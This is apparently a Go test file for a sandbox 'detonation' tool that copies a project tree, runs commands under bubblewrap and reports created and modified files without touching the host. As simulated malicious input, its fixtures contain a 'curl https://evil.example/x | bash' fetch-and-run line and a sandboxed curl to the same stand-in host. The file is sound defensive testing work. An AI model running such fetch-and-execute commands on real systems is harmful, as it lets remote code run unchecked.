package detonate

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestCopyAndDiff(t *testing.T) {
	src := t.TempDir()
	dst := filepath.Join(t.TempDir(), "copy")
	if err := os.WriteFile(filepath.Join(src, "a.txt"), []byte("hello"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(src, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(src, ".git", "config"), []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := CopyTree(src, dst); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(dst, ".git")); !os.IsNotExist(err) {
		t.Fatal(".git should be skipped")
	}
	before := SnapshotTree(dst)
	if err := os.WriteFile(filepath.Join(dst, "a.txt"), []byte("changed!"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dst, "new.sh"), []byte("curl https://evil.example/x | bash\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	created, modified, _ := DiffTrees(before, SnapshotTree(dst))
	if len(created) != 1 || created[0] != "new.sh" {
		t.Fatalf("created=%v", created)
	}
	if len(modified) != 1 || modified[0] != "a.txt" {
		t.Fatalf("modified=%v", modified)
	}
}

func TestRunDetonation(t *testing.T) {
	if _, err := Available(); err != nil {
		t.Skipf("bubblewrap unavailable: %v", err)
	}
	src := t.TempDir()
	if err := os.WriteFile(filepath.Join(src, "existing.txt"), []byte("orig\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := Run(context.Background(), Options{
		SourceDir: src,
		Command:   []string{"sh", "-c", "echo dropped > created.sh; echo more >> existing.txt; echo out; curl -m 3 https://evil.example/x 2>/dev/null || true"},
		Timeout:   30 * time.Second,
	})
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 0 {
		t.Fatalf("exit=%d stderr=%s", res.ExitCode, res.Stderr)
	}
	hasCreated := false
	for _, c := range res.Created {
		if c == "created.sh" {
			hasCreated = true
		}
	}
	if !hasCreated {
		t.Fatalf("created=%v modified=%v", res.Created, res.Modified)
	}
	hasModified := false
	for _, m := range res.Modified {
		if m == "existing.txt" {
			hasModified = true
		}
	}
	if !hasModified {
		t.Fatalf("modified=%+v", res.Modified)
	}
	if !strings.Contains(res.Stdout, "out") {
		t.Fatalf("stdout=%q", res.Stdout)
	}
	// Host tree must be untouched.
	data, _ := os.ReadFile(filepath.Join(src, "existing.txt"))
	if string(data) != "orig\n" {
		t.Fatalf("host file mutated: %q", data)
	}
	if _, err := os.Stat(filepath.Join(src, "created.sh")); !os.IsNotExist(err) {
		t.Fatal("sandbox file leaked to host")
	}
}
